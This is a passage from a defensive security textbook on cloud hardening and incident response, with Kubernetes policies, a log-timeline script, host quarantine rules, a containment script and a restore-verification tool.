CKV_K8S_38: "Ensure that Service Account Tokens are only mounted where necessary"
CKV_K8S_40: "Containers should run as a high UID to avoid host conflict"
CKV_K8S_29: "Apply security context to your pods and containers"
CKV_K8S_20: "Containers should not run with allowPrivilegeEscalation"
CKV_K8S_13: "Memory limits should be set"
CKV_K8S_22: "Use read-only filesystem for containers where possible"
CKV_K8S_8: "Liveness Probe Should be Configured"
CKV_K8S_31: "Ensure that the seccomp profile is set to docker/default or runtime/default"
CKV2_K8S_6: "Minimize the admission of pods which lack an associated NetworkPolicy"
```

Nineteen failures, the worst being a privileged container (which can take over the node), root execution, a mutable `latest` tag and no network policy. The hardened version addresses each one and adds a default-deny network policy plus a policy allowing only the traffic the API needs (from the ingress controller, to the database, and DNS):

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: reports-api
  namespace: finance
spec:
  replicas: 2
  selector:
    matchLabels: {app: reports-api}
  template:
    metadata:
      labels: {app: reports-api}
    spec:
      automountServiceAccountToken: false     # the app does not call the Kubernetes API
      securityContext:
        runAsNonRoot: true
        runAsUser: 10001
        runAsGroup: 10001
        seccompProfile: {type: RuntimeDefault}
      containers:
        - name: api
          # Pin by digest so the image cannot change under you
          image: registry.example.com/reports-api@sha256:4f9c2a1e8b7d6c5f4e3d2c1b0a9f8e7d6c5b4a3f2e1d0c9b8a7f6e5d4c3b2a1f
          imagePullPolicy: Always
          ports:
            - containerPort: 8080
          securityContext:
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities: {drop: ["ALL"]}
          resources:
            requests: {cpu: 100m, memory: 128Mi}
            limits: {cpu: 500m, memory: 256Mi}
          livenessProbe:
            httpGet: {path: /healthz, port: 8080}
          readinessProbe:
            httpGet: {path: /ready, port: 8080}
---
# Default deny: pods in this namespace accept no traffic unless another policy allows it
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: default-deny
  namespace: finance
spec:
  podSelector: {}
  policyTypes: [Ingress, Egress]
---
# Allow only the ingress controller to reach the API, and the API only to reach the database
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: reports-api
  namespace: finance
spec:
  podSelector:
    matchLabels: {app: reports-api}
  policyTypes: [Ingress, Egress]
  ingress:
    - from:
        - namespaceSelector:
            matchLabels: {kubernetes.io/metadata.name: ingress-nginx}
      ports: [{port: 8080, protocol: TCP}]
  egress:
    - to:
        - podSelector:
            matchLabels: {app: reports-db}
      ports: [{port: 5432, protocol: TCP}]
    - to:
        - namespaceSelector:
            matchLabels: {kubernetes.io/metadata.name: kube-system}
          podSelector:
            matchLabels: {k8s-app: kube-dns}
      ports: [{port: 53, protocol: UDP}, {port: 53, protocol: TCP}]
```

```text
$ checkov -d k8s-secure --framework kubernetes --compact --quiet
Passed checks: 89, Failed checks: 0, Skipped checks: 0
```

The image digest in the example is a placeholder; use the real digest your build produces. The application must also be written to tolerate a read-only filesystem (write temporary files to a mounted `emptyDir` volume) and to run as a non-root user, which is easiest to build in from the start.

### 11.9 Responding to cloud incidents

Cloud incidents move fast, because attackers automate. Prepare in advance:

- Know how to **disable a credential** quickly in each provider, and who has the rights to do it.
- **Preserve evidence**: deactivate rather than delete keys and users at first; snapshot disks of affected instances before terminating them; export relevant logs to protected storage.
- **Check every region**: attackers often launch resources (for example cryptocurrency miners) in regions you never use. Organisation-level guardrails that block unused regions prevent this.
- **Look for persistence**: new users, keys, roles with external trust, Lambda functions, scheduled jobs and modified policies.
- **Mind the bill**: cost anomaly alerts are a surprisingly good intrusion detector.

### Key points

- You always own your data and your identities; most cloud breaches come from credentials, permissions and exposed storage.
- Lock down root, use SSO and roles instead of long-lived keys, grant least privilege and enforce organisation-level guardrails.
- Turn on control-plane audit logs centrally and immutably, plus targeted data-plane and flow logs, and alert on the high-value events.
- Scan infrastructure as code in CI and live configuration with CSPM; record decisions for findings you accept.
- Require IMDSv2, keep services private and never expose admin ports to the internet.
- For containers and Kubernetes: minimal signed images, non-root and unprivileged pods, restricted Pod Security, default-deny network policies, RBAC, admission control and runtime detection.

### Exercises

1. **(E)** In the shared responsibility model, who is responsible for patching the operating system of a managed database service, and who is responsible for the database's user permissions?
2. **(E)** Why does deactivating, rather than deleting, a compromised access key help an investigation?
3. **(M)** Extend `cloudtrail_triage.py` to flag `AssumeRole` calls where the caller's account ID differs from the role's account, and `UpdateAssumeRolePolicy` changes that add a principal from another account. Create test records for each.
4. **(M)** Write a Service Control Policy (JSON) that denies `cloudtrail:StopLogging`, `cloudtrail:DeleteTrail` and `guardduty:DeleteDetector` for everyone except a named security role. Explain why this belongs at the organisation level rather than in each account.
5. **(M)** Add an access-logging configuration to `secure/main.tf` for the reports bucket (logging to a separate log bucket), and add a `checkov:skip` comment with a reason for the cross-region replication finding. Re-run Checkov and show the result.
6. **(H)** In a free-tier or sandbox cloud account, create a CloudTrail trail, perform the attacker's steps from Section 11.4 yourself with a test user, then find them with the triage script and write a short incident timeline. Delete everything afterwards.


## Chapter 12. Incident Response: Preparation, Detection and Analysis

Every organisation will have security incidents. What separates a bad week from a business-ending crisis is mostly decided before the incident starts: whether there is a plan, whether people know their roles, whether the logs exist and whether anyone has practised. This chapter covers preparing for incidents and the first critical phase of handling one: detecting it, deciding how serious it is, and working out what happened. Chapter 13 continues with containment, eradication, recovery and lessons learned.

### 12.1 Incident response frameworks

**NIST SP 800-61 Revision 3** (April 2025) is the most widely used guide. Earlier editions described a four-phase lifecycle: preparation; detection and analysis; containment, eradication and recovery; and post-incident activity. Revision 3 recasts incident response in terms of the six CSF 2.0 functions (Chapter 1): **Govern, Identify and Protect** cover preparation and continuous improvement, while **Detect, Respond and Recover** cover handling an incident. The activities are the same; the new framing stresses that incident response is part of overall risk management, not a separate silo. The **SANS** model (Preparation, Identification, Containment, Eradication, Recovery, Lessons learned) is also common, and **ISO/IEC 27035** is the international standard.

This book uses the familiar phases as chapter structure because they map to what responders actually do in order:

| Phase | Key question | Chapter |
| --- | --- | --- |
| Preparation | Are we ready? | 12 |
| Detection and analysis | What is happening, and how bad is it? | 12 |
| Containment | How do we stop it spreading? | 13 |
| Eradication and recovery | How do we remove the attacker and get back to normal? | 13 |
| Post-incident activity | What do we learn and change? | 13 |

A few definitions matter. An **event** is any observable occurrence. A **security incident** is an event that actually or potentially jeopardises the confidentiality, integrity or availability of systems or data, or violates policy. A **breach** usually means confirmed unauthorised access to data, and often carries legal notification duties. Use the words carefully in writing: calling something a "breach" too early can trigger legal consequences.

### 12.2 Preparation: the incident response plan

An incident response plan should be short enough that people read it. It answers:

1. **Scope and authority.** What counts as an incident, and who may declare one, isolate systems, shut down services or engage outside help without further approval.
2. **Roles.** Who does what (Section 12.3), with named primary and backup people and out-of-hours contacts.
3. **Severity levels** and what each triggers (Section 12.4).
4. **Communication**: internal escalation, executives, legal, communications team, customers, regulators, law enforcement, insurers.
5. **Playbooks** for common incident types (Section 12.5).
6. **Evidence handling**: how to preserve and document evidence (Chapter 14).
7. **External support**: incident response retainer, cyber insurer's panel firms, legal counsel, forensic specialists, and when to call them.
8. **Post-incident review** and how the plan is updated.

Store the plan, contact lists and playbooks somewhere that will still work if your main systems are down or compromised: printed copies, an offline store, or a separate cloud account. Ransomware that encrypts the file server holding the incident response plan is a classic and avoidable failure.

Preparation also means **having the capability**: central logging with enough retention (Chapter 5), endpoint detection and response that can isolate hosts and collect data remotely, forensic tools and storage ready to use, accounts for responders pre-created, and out-of-band communication (a separate chat or phone bridge) in case email and chat are compromised.

### 12.3 Roles

| Role | Responsibilities |
| --- | --- |
| Incident commander (incident manager) | Owns the response; sets priorities; makes or escalates decisions; runs the cadence of updates. Does not do hands-on analysis. |
| Technical lead | Directs investigation and containment; assigns analysts; owns the technical picture. |
| Analysts and responders | Investigate, collect evidence, contain, eradicate. |
| Scribe | Keeps the incident log: decisions, actions, times, who did what. |
| Communications lead | Internal and external messaging, with legal approval. |
| Legal counsel | Privilege, regulatory and contractual notification, law enforcement contact. |
| Business owner | Decides on business trade-offs (shutting down a system, paying overtime, informing customers). |
| Executive sponsor | Authority for major decisions and resources. |

In a small organisation one person may hold several roles, but keep the incident commander separate from hands-on work whenever possible. Someone has to keep the big picture while everyone else is deep in logs.

### 12.4 Severity levels

A severity scale makes escalation consistent. Base it on impact and scope, not on how alarming the alert sounds:

| Severity | Criteria (examples) | Response |
| --- | --- | --- |
| SEV1 Critical | Widespread ransomware; confirmed theft of sensitive data; compromise of domain admin or cloud org admin; outage of critical services | Incident commander and executives engaged immediately; 24x7 response; consider external IR firm and legal counsel; regulatory clocks may start |
| SEV2 High | Confirmed compromise of a server or privileged account, contained to a limited scope; malware on several machines | IR team engaged within an hour; management informed; working-hours plus on-call |
| SEV3 Medium | Single compromised workstation or user account with no sign of spread; successful phishing with credentials changed quickly | Handled by SOC or IR during working hours |
| SEV4 Low | Blocked attacks; policy violations; suspicious activity under investigation | Normal SOC process |

Severity can and should change as you learn more. Re-assess at each update.

### 12.5 Playbooks

A **playbook** is a step-by-step guide for a specific incident type: what to check first, what data to collect, containment options and their trade-offs, who to involve and when. Start with the incident types you are most likely to face:

- Phishing and credential compromise
- Business email compromise (attackers in a mailbox, often redirecting payments)
- Malware on a workstation
- Ransomware
- Compromised cloud credentials (Chapter 11)
- Data exposure or exfiltration
- Insider misuse
- Denial of service
- Compromise of an internet-facing system (web shell, edge-device exploit)

Keep playbooks as checklists, not essays, and test them in tabletop exercises (Chapter 16). Automate the repetitive parts (enrichment, isolation, account disablement) with SOAR where you can, with a human approving disruptive steps.

### 12.6 Detection: where incidents come from

Incidents reach the responders from many sources: SIEM and EDR alerts, threat hunts, users reporting phishing or odd behaviour, IT staff noticing something strange, third parties (a customer, a partner, a security researcher, law enforcement or a government agency), and sometimes the attacker (a ransom note). A surprising number of serious incidents are first reported externally. Make it easy to report: a clear internal address or button, a `security.txt` for outsiders, and an on-call rota that answers.

### 12.7 Triage: the first hour

The first decisions set the course of the incident. Work through these questions quickly, writing down answers and times:

1. **Is it real?** Confirm the activity with a second source if you can (EDR plus network, logs plus a user).
2. **What is affected?** Which hosts, accounts, data and services?
3. **Is it ongoing?** Is the attacker active now, and are they spreading?
4. **What is the potential impact?** Sensitive data, critical services, safety, legal obligations?
5. **What severity is it**, and who needs to know now?
6. **What evidence might we lose?** Volatile data on running machines, logs about to roll over, cloud resources an attacker might delete (Chapter 14 covers order of volatility).
7. **Do we need to act immediately** to stop harm (Chapter 13), or can we observe a little longer to understand scope?

Open an incident record straight away, even for a suspected incident. A simple template:

```text
Incident ID:        IR-2026-0147
Status:             Open (investigating)      Severity: SEV2 (provisional)
Declared:           2026-12-22 09:41 UTC by A. Analyst
Incident commander: R. Lead               Technical lead: S. Responder
Summary:            PowerShell script downloaded from external IP by WS-040 (10.0.10.40)
                    after macro execution; possible related beacon from 10.0.10.25.
Affected assets:    WS-040, WS-025 (suspected), user j.doe
Indicators:         203.0.113.50 (download), 198.51.100.66:8080 (beacon), update.ps1
Actions log:        (time, who, what, result)
Decisions log:      (time, decision, who decided, why)
Evidence log:       (item, hash, collected by, time, location)
Next update:        11:00 UTC
```

### 12.8 Analysis: building the picture

Analysis answers three questions: **how did they get in, what did they do, and where are they now?** The main tools are the timeline, scoping and pivoting.

**The timeline** is the backbone of every investigation. Gather events from every relevant source, normalise timestamps to UTC (Chapter 5), and order them. Patterns that are invisible in one log become obvious across several. This script merges three of the formats used earlier in this book (normalised SSH events, Suricata alerts and CloudTrail records) into one timeline, with filters for time and text, and optional CSV output for a spreadsheet or report:

```python
#!/usr/bin/env python3
"""timeline.py: merge events from several log sources into one UTC timeline.

Supported inputs (detected by file content):
  ECS-style JSON lines (for example from auth_to_json.py, Chapter 5)
  Suricata EVE JSON (alerts only), Chapter 7
  AWS CloudTrail JSON ({"Records": [...]}), Chapter 11
Usage: python3 timeline.py FILE... [--grep TEXT] [--since ISO] [--until ISO] [--csv out.csv]
"""
import argparse
import csv
import json
from datetime import datetime, timezone


def utc(ts):
    """Parse the timestamp styles these sources use and return an aware UTC datetime."""
    ts = ts.replace("Z", "+00:00")
    if len(ts) > 5 and ts[-5] in "+-" and ts[-3] != ":":      # +0000 -> +00:00
        ts = ts[:-2] + ":" + ts[-2:]
    return datetime.fromisoformat(ts).astimezone(timezone.utc)


def read_cloudtrail(data):
    for r in data["Records"]:
        who = r["userIdentity"].get("userName") or r["userIdentity"]["type"]
        detail = r["eventName"] + (f" ({r['errorCode']})" if r.get("errorCode") else "")
        yield utc(r["eventTime"]), "cloudtrail", who, r["sourceIPAddress"], detail


def read_lines(path):
    with open(path) as f:
        for line in f:
            e = json.loads(line)
            if e.get("event_type") == "alert":                       # Suricata EVE
                yield (utc(e["timestamp"]), "suricata", e["src_ip"], e["dest_ip"],
                       e["alert"]["signature"])
            elif "event" in e and "@timestamp" in e:                 # ECS
                yield (utc(e["@timestamp"]), e["host"]["name"], e.get("user", {}).get("name", ""),
                       e.get("source", {}).get("ip", ""),
                       f"{e['event']['action']} {e['event']['outcome']}")


def read_any(path):
    with open(path) as f:
        first = f.read(1)
        f.seek(0)
        if first == "{":
            try:
                data = json.load(f)
                if "Records" in data:
                    yield from read_cloudtrail(data)
                    return
            except json.JSONDecodeError:
                pass                                                 # JSON lines, not one object
    yield from read_lines(path)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("files", nargs="+")
    ap.add_argument("--grep", help="keep rows containing this text (case-insensitive)")
    ap.add_argument("--since")
    ap.add_argument("--until")
    ap.add_argument("--csv")
    args = ap.parse_args()

    rows = sorted(row for p in args.files for row in read_any(p))
    if args.since:
        rows = [r for r in rows if r[0] >= utc(args.since)]
    if args.until:
        rows = [r for r in rows if r[0] <= utc(args.until)]
    if args.grep:
        rows = [r for r in rows if args.grep.lower() in " ".join(map(str, r)).lower()]

    for ts, source, actor, addr, detail in rows:
        print(f"{ts:%Y-%m-%d %H:%M:%S}Z  {source:<11} {actor:<15} {addr:<16} {detail}")
    if args.csv:
        with open(args.csv, "w", newline="") as f:
            w = csv.writer(f)
            w.writerow(["timestamp_utc", "source", "actor", "address", "detail"])
            w.writerows([[r[0].isoformat(), *r[1:]] for r in rows])
    print(f"\n{len(rows)} events")


if __name__ == "__main__":
    main()
```

Asking "what else happened in the 40 minutes around the first alert?" across all three sources from earlier chapters:

```text
$ python3 timeline.py ssh_events.jsonl eve.json cloudtrail.json \
      --since 2026-12-22T09:00:00Z --until 2026-12-22T09:40:00Z --csv window.csv
2026-12-22 09:02:46Z  web01       pi              198.51.100.23    ssh_login_invalid_user failure
2026-12-22 09:05:00Z  suricata    10.0.10.25      198.51.100.66    BOOK HTTP request with a raw IP address as the Host
2026-12-22 09:14:52Z  web01       ubuntu          198.51.100.23    ssh_login_invalid_user failure
2026-12-22 09:20:00Z  suricata    10.0.10.40      203.0.113.50     BOOK HTTP request with a raw IP address as the Host
2026-12-22 09:20:00Z  suricata    10.0.10.40      203.0.113.50     BOOK PowerShell script downloaded over plain HTTP
2026-12-22 09:20:00Z  suricata    10.0.10.40      203.0.113.50     BOOK Windows PowerShell user agent to external host
2026-12-22 09:30:05Z  cloudtrail  j.chen          203.0.113.200    ConsoleLogin
2026-12-22 09:33:28Z  suricata    10.0.10.31      10.0.20.53       BOOK DNS query with a 40+ character label (possible tunnelling)
2026-12-22 09:35:17Z  web01       oracle          198.51.100.23    ssh_login_invalid_user failure

9 events
```

The merged view puts the internet scanner's background noise, the beacon from `10.0.10.25`, the PowerShell download on `10.0.10.40`, a cloud console login without MFA and the DNS tunnel from `10.0.10.31` side by side. An analyst can now ask the right questions: are the three internal hosts related (same user, same phishing email, same malware)? Is `j.chen`'s MFA-less login from `203.0.113.200` connected, or a coincidence? For serious investigations, dedicated tools build super-timelines from hundreds of artifact types: **Plaso** (`log2timeline`) for disk images and logs, and **Timesketch** for collaborative analysis of large timelines.

**Scoping** finds every affected system and account. Take each indicator you confirm (a hash, an IP address, a domain, a user agent, a file name, a scheduled task name, a compromised account) and search the whole environment for it. Each new finding produces new indicators; repeat until the set stops growing. Use EDR to search endpoints, the SIEM for logs, and DNS and proxy logs for network indicators.

**Pivoting** follows relationships: from a malicious process to its parent and children, from a host to the accounts that logged on to it, from an account to every host it touched, from a domain to every host that resolved it.

Write down what you know, what you suspect and what you do not know, and keep them separate. Investigations go wrong when an early guess hardens into an assumption nobody re-checks.

### 12.9 Communication during an incident

- **Use out-of-band channels** when there is any chance the attacker can read email or chat. Assume they can in any serious intrusion involving identity systems.
- **Set a cadence**: regular, short updates at fixed times (for example every two hours for SEV1) stop people interrupting responders for news.
- **Separate audiences**: technical working channel, management updates (impact, actions, decisions needed, next update) and external communications (approved by legal and communications).
- **Be precise and honest**: say what is confirmed, what is suspected and what is unknown.

### 12.10 Legal and regulatory duties

Many incidents trigger legal obligations with short deadlines, so involve legal counsel early. Examples (check which apply to you):

| Rule | Who it applies to | Duty |
| --- | --- | --- |
| EU GDPR, Article 33 | Organisations processing personal data of people in the EU | Notify the supervisory authority within 72 hours of becoming aware of a personal data breach, unless it is unlikely to result in risk to people |
| EU NIS2 Directive | Essential and important entities in covered sectors | Early warning within 24 hours of becoming aware of a significant incident, notification within 72 hours, final report within one month |
| US SEC rules (Form 8-K, Item 1.05) | US-listed public companies | Disclose a material cybersecurity incident within four business days of determining it is material |
| US HIPAA Breach Notification Rule | Health care entities and business associates | Notify affected individuals without unreasonable delay and no later than 60 days after discovery |
| Contracts and cyber insurance | Varies | Notify customers or insurers within agreed periods; insurers often require using their approved firms |

Clocks often start when you "become aware", so the incident record's timestamps matter. Keep evidence and analysis under legal privilege where your jurisdiction allows, which usually means engaging outside forensic firms through counsel.

### Key points

- NIST SP 800-61r3 frames incident response within CSF 2.0; the practical phases are preparation, detection and analysis, containment, eradication and recovery, and lessons learned.
- Write a short plan with clear authority, roles, severity levels, communication paths and playbooks, and keep it available offline.
- Keep the incident commander out of hands-on work; appoint a scribe and log every action and decision with its time.
- Triage fast: confirm, scope, assess impact, set severity, protect volatile evidence, decide whether to act now.
- Build a UTC timeline across all sources, scope by searching for every indicator, and keep facts, suspicions and unknowns separate.
- Communicate out of band on a fixed cadence, and involve legal counsel early because notification clocks are short.

### Exercises

1. **(E)** What is the difference between a security event, a security incident and a breach? Why does the word you use in an email matter?
2. **(E)** Why should the incident commander avoid doing hands-on analysis?
3. **(M)** Assign a severity from Section 12.4 to each scenario and explain your reasoning: (a) one user entered their password on a phishing site, and the account was disabled 10 minutes later with no logins in between; (b) ransomware notes appear on three file servers; (c) a developer's laptop shows a known infostealer, and the developer has production cloud access.
4. **(M)** Extend `timeline.py` to read the Linux `auth.log` lines directly (reuse the parser from Chapter 5) and the process events from Chapter 8, and produce a merged timeline for host `WS017`.
5. **(M)** Write a one-page playbook (as a checklist) for business email compromise, covering detection signs, first actions, evidence to collect, containment, people to involve and customer communication.
6. **(H)** Draft an incident response plan for a 200-person company following Section 12.2. Keep it under four pages, and include the severity table, roles with backups, and the first-hour checklist.


## Chapter 13. Containment, Eradication, Recovery and Lessons Learned

Once you understand an incident well enough, you act: stop the damage spreading, remove the attacker completely, restore normal operation safely, and learn from what happened. Acting too early tips off the attacker and leaves parts of their access in place; acting too late lets them do more harm. This chapter covers how to make that call and how to carry out each phase, with playbooks for the two incident types that cause the most damage, ransomware and business email compromise.

### 13.1 When to contain

The central tension is **containment versus observation**. Containing immediately limits harm, but a sophisticated attacker who notices will change tools, accelerate their plans (for example, start encrypting) or hide deeper. Observing for a while lets you find all their footholds, so that when you act you remove everything at once.

Contain immediately when:

- data is actively being stolen or destroyed, or ransomware is spreading,
- safety or critical services are at risk,
- the attacker has (or is about to get) domain or cloud administrator access,
- legal or regulatory duties require it.

Consider a short period of observation, with tight monitoring and a containment plan ready, when the activity is limited, you lack scope, and premature action would just make the attacker switch to footholds you have not found. This is a business and risk decision for the incident commander and business owner, not for the analyst alone. Record the decision and the reasons.

### 13.2 Containment options

| Option | Effect | Trade-off |
| --- | --- | --- |
| EDR network isolation | Host can talk only to the EDR console | Fast and reversible; keeps the machine running for memory collection |
| Host firewall quarantine | Similar, without EDR | Needs admin access; existing allow rules may still apply |
| Switch port or VLAN change | Moves the host to a quarantine network | Works on devices without agents; may need network team |
| Disable account, reset password, revoke sessions | Stops credential use | Tokens already issued may live on unless revoked; attacker may have other accounts |
| Block indicators | Firewall, proxy, DNS and email blocks on attacker infrastructure | Easy; attackers change infrastructure |
| Shut down or disconnect a service | Stops all access | Business impact; loses volatile evidence if machines are powered off |
| Segment or cut network links | Isolates whole sites or zones | Drastic but sometimes right for spreading ransomware |

Prefer containment that **keeps the system running** so you can still collect memory and live data (Chapter 14). Never simply power off a compromised machine unless spreading damage forces you to; you lose memory contents, which may hold the only copy of the attacker's tools and keys.

**Linux host quarantine.** When EDR is unavailable, a temporary nftables table can isolate a Linux server while keeping responders' access. It uses a higher priority than the normal ruleset, so it applies first, and it can be removed with one command:

```text
#!/usr/sbin/nft -f
# quarantine.nft: isolate a compromised Linux host but keep responders' access.
# Allows only the EDR/management server and the forensic workstation; drops and logs the rest.
# Load with: nft -f quarantine.nft   (remove with: nft delete table inet quarantine)

define RESPONDERS = { 10.0.30.50, 10.0.30.51 }     # forensic workstation, jump host
define EDR_SERVER = 10.0.20.15

table inet quarantine {
    chain input {
        type filter hook input priority -10; policy drop;
        iif "lo" accept
        ip saddr $RESPONDERS tcp dport 22 accept
        ip saddr $EDR_SERVER accept
        ct state established,related ip saddr { $RESPONDERS, $EDR_SERVER } accept
        log prefix "quarantine-in: " level warn
    }
    chain output {
        type filter hook output priority -10; policy drop;
        oif "lo" accept
        ip daddr $RESPONDERS ct state established,related accept
        ip daddr $EDR_SERVER accept
        log prefix "quarantine-out: " level warn
    }
}
```

```text
$ sudo nft -c -f quarantine.nft && echo "nft -c: OK"
nft -c: OK
```

**User and Windows host containment.** This PowerShell script performs the usual first steps for a compromised user and workstation: disable the account, reset the password twice, revoke cloud sessions and tokens, and isolate the workstation with Windows Firewall while keeping the EDR server reachable. It was checked with the PowerShell parser but not run, because the test machine was Linux:

```powershell
# Invoke-Containment.ps1: first containment steps for a compromised user and workstation.
# Run from an admin workstation with the ActiveDirectory and Microsoft.Graph modules. Not run here.
param(
    [Parameter(Mandatory)] [string] $SamAccountName,
    [Parameter(Mandatory)] [string] $UserPrincipalName,
    [Parameter(Mandatory)] [string] $ComputerName,
    [Parameter(Mandatory)] [string] $IncidentId
)

# 1. Disable the on-premises account and record why
Disable-ADAccount -Identity $SamAccountName
Set-ADUser -Identity $SamAccountName -Description "Disabled $(Get-Date -Format s) for $IncidentId"

# 2. Reset the password twice so any captured hash or cached credential is useless
foreach ($i in 1..2) {
    $pw = ConvertTo-SecureString ([guid]::NewGuid().ToString() + 'aA1!') -AsPlainText -Force
    Set-ADAccountPassword -Identity $SamAccountName -Reset -NewPassword $pw
}

# 3. Revoke cloud sessions and refresh tokens (Microsoft Entra ID)
Connect-MgGraph -Scopes 'User.RevokeSessions.All' -NoWelcome
Revoke-MgUserSignInSession -UserId $UserPrincipalName | Out-Null

# 4. Network-isolate the workstation with Windows Firewall, keeping the EDR server reachable
Invoke-Command -ComputerName $ComputerName -ScriptBlock {
    param($Edr)
    New-NetFirewallRule -DisplayName 'IR-allow-EDR-out' -Direction Outbound -RemoteAddress $Edr -Action Allow | Out-Null
    New-NetFirewallRule -DisplayName 'IR-allow-EDR-in'  -Direction Inbound  -RemoteAddress $Edr -Action Allow | Out-Null
    Set-NetFirewallProfile -All -DefaultInboundAction Block -DefaultOutboundAction Block -Enabled True
} -ArgumentList '10.0.20.15'

Write-Output "$(Get-Date -Format s) $IncidentId contained user $SamAccountName and host $ComputerName"
```

Two cautions. First, setting the default firewall action to block does not remove existing *allow* rules on the host (for example a rule allowing RDP from the management network), so check enabled rules or prefer EDR isolation. Second, revoking refresh tokens in Entra ID does not instantly kill every access token already issued; they can stay valid until they expire (often up to an hour), unless the application supports continuous access evaluation. Plan for that window.

**Contain the whole attack, not just one machine.** If the attacker has domain admin rights, isolating one laptop achieves little. Scope (Chapter 12) tells you which accounts, hosts and cloud identities to contain together, ideally in one coordinated action so the attacker cannot use one foothold to restore another.

### 13.3 Eradication

Eradication removes everything the attacker left: malware, web shells, backdoor accounts, scheduled tasks, services, registry run keys, SSH keys, cloud users and keys, mailbox rules, OAuth app grants and any configuration changes.

**Rebuild or clean?** For anything an attacker controlled with administrator rights, rebuilding from known-good media is far safer than cleaning, because you can never be sure you found every change. Clean only low-value systems with well-understood, limited infections, and verify afterwards.

**Reset credentials in the right order.** Credentials the attacker may have seen must be reset, after their persistence is removed (otherwise they simply capture the new ones):

1. Accounts with known compromise, and their sessions and tokens.
2. Privileged accounts: domain admins, cloud administrators, service accounts with high rights.
3. Service and application secrets they could have read (database passwords, API keys, certificates).
4. If domain controllers were compromised: the **KRBTGT** account, twice with replication time in between (Chapter 3), plus all privileged accounts, because forged Kerberos tickets otherwise stay valid.
5. In the worst cases, every user password.

**Close the way in.** Patch the exploited vulnerability, fix the misconfiguration, remove the exposed service or enforce MFA where it was missing. Without this the attacker can simply return.

### 13.4 Recovery

Recovery returns systems to normal operation, carefully, because attackers frequently try to come back.

- **Restore from clean backups.** Find the last backup from before the first malicious activity (the timeline from Chapter 12 tells you when that was) and confirm it does not contain the attacker's changes.
- **Verify integrity** of restored files and systems before reconnecting them.
- **Restore in priority order**: identity and core infrastructure first, then the services the business needs most.
- **Monitor closely** for weeks after recovery, with detections for every indicator from the incident.
- **Bring systems back gradually**, watching each stage, rather than reconnecting everything at once.

**Worked example: verifying a restored web application.** During an incident involving a web shell, the team restores a web application from backup and wants to know whether the restored copy differs from the release that was deployed. When each release is built, the pipeline records a SHA-256 manifest of its files. This script creates such manifests and checks a directory against one:

```python
#!/usr/bin/env python3
"""verify_restore.py: compare a restored directory with a known-good SHA-256 manifest.

Create a manifest while the system is known to be good (for example after each release):
    python3 verify_restore.py manifest /srv/app > app.manifest
Check a restored or suspect copy against it:
    python3 verify_restore.py check /srv/app app.manifest
"""
import hashlib
import os
import sys


def sha256(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for block in iter(lambda: f.read(1 << 16), b""):
            h.update(block)
    return h.hexdigest()


def walk(root):
    for dirpath, _dirs, files in os.walk(root):
        for name in files:
            full = os.path.join(dirpath, name)
            yield os.path.relpath(full, root), sha256(full)


def main():
    mode, root = sys.argv[1], sys.argv[2]
    if mode == "manifest":
        for rel, digest in sorted(walk(root)):
            print(f"{digest}  {rel}")
        return
    expected = {}
    with open(sys.argv[3]) as f:
        for line in f:
            digest, rel = line.rstrip("\n").split("  ", 1)
            expected[rel] = digest
    actual = dict(walk(root))
    changed = sorted(r for r in expected.keys() & actual.keys() if expected[r] != actual[r])
    missing = sorted(expected.keys() - actual.keys())
    added = sorted(actual.keys() - expected.keys())
    for label, items in (("CHANGED", changed), ("MISSING", missing), ("NEW", added)):
        for rel in items:
            print(f"{label:<8}{rel}")
    ok = not (changed or missing or added)
    print(f"\n{len(actual)} files checked: " + ("matches manifest" if ok else
          f"{len(changed)} changed, {len(missing)} missing, {len(added)} new"))
    sys.exit(0 if ok else 1)


if __name__ == "__main__":
    main()
```

The manifest recorded for the release:

```text
b9bc08836f248af99b92de0ed66f8d15b92cf449f27f8c397ee4a6dd005b49de  config/app.ini
024f86572adb7edffa9f7357d030a30fe2f0527b7d1a405e370523b2615499ec  index.php
2708d73bf31c36cdfa1aa466551ed101017280fa546caba4473cfef6e92a93b5  static/site.css
60108bbafe2654656c1a575e04b23948df3e8f3fb08b5af8b9a57bec9b414b0d  upload.php
```

Checking the restored copy:

```text
$ python3 verify_restore.py check restored app.manifest
CHANGED upload.php
MISSING static/site.css
NEW     static/.cache.php

4 files checked: 1 changed, 1 missing, 1 new
```

The backup was taken after the attacker had already modified `upload.php` (appending an `eval` web shell) and planted a hidden file, `static/.cache.php`; it is also missing a stylesheet. This backup is not clean. The team restores from an earlier one, or better, redeploys the release from the build system and restores only the data, not the code. The same check, run regularly on production, is a simple file integrity monitor for web applications (Chapter 2).

### 13.5 Playbook: ransomware

Ransomware is usually the last step of an intrusion that began days or weeks earlier, so treat it as a full compromise, not a malware cleanup.

**Immediate actions (first hours):**

1. Declare a SEV1 incident; engage the incident commander, executives, legal counsel and your insurer (who may require their approved response firm).
2. Contain spread: isolate affected hosts with EDR; if encryption is spreading fast, disconnect affected network segments or the site from the rest of the network and the internet. Disable accounts known to be used by the attacker.
3. **Protect backups**: confirm offline and immutable copies are intact and disconnect backup systems from the compromised network.
4. Preserve evidence: keep affected machines running if possible, collect memory from a sample of them (Chapter 14), save the ransom note and a sample of encrypted files, export relevant logs.
5. Do not delete anything, wipe machines or contact the attackers yet.

**Investigation:** establish initial access (often a VPN or edge-device vulnerability, stolen credentials or phishing), what accounts were used, which data was stolen before encryption (most groups now exfiltrate data and threaten to publish it, so-called *double extortion*), and which systems are affected.

**Decisions:** whether to pay is a business and legal decision taken with executives, counsel, insurers and often law enforcement. Payment does not guarantee working decryption or deletion of stolen data, may fund further crime, and in some cases may be illegal where the group is under sanctions. Check whether a free decryptor exists (the No More Ransom project collects them). Report to law enforcement and, where required, regulators (Chapter 12).

**Recovery:** rebuild identity infrastructure first if domain controllers were compromised (in a clean, isolated environment), reset all credentials including KRBTGT twice, restore from clean backups, harden what let the attacker in, and monitor intensively.

### 13.6 Playbook: business email compromise

In business email compromise (BEC), an attacker gains access to a mailbox (usually by phishing the password or session) and uses it to redirect payments, request gift cards or steal information. Losses come from fraud rather than malware.

1. **Contain the account**: reset the password, revoke sessions and tokens, require MFA re-registration, and check MFA methods for any the attacker added.
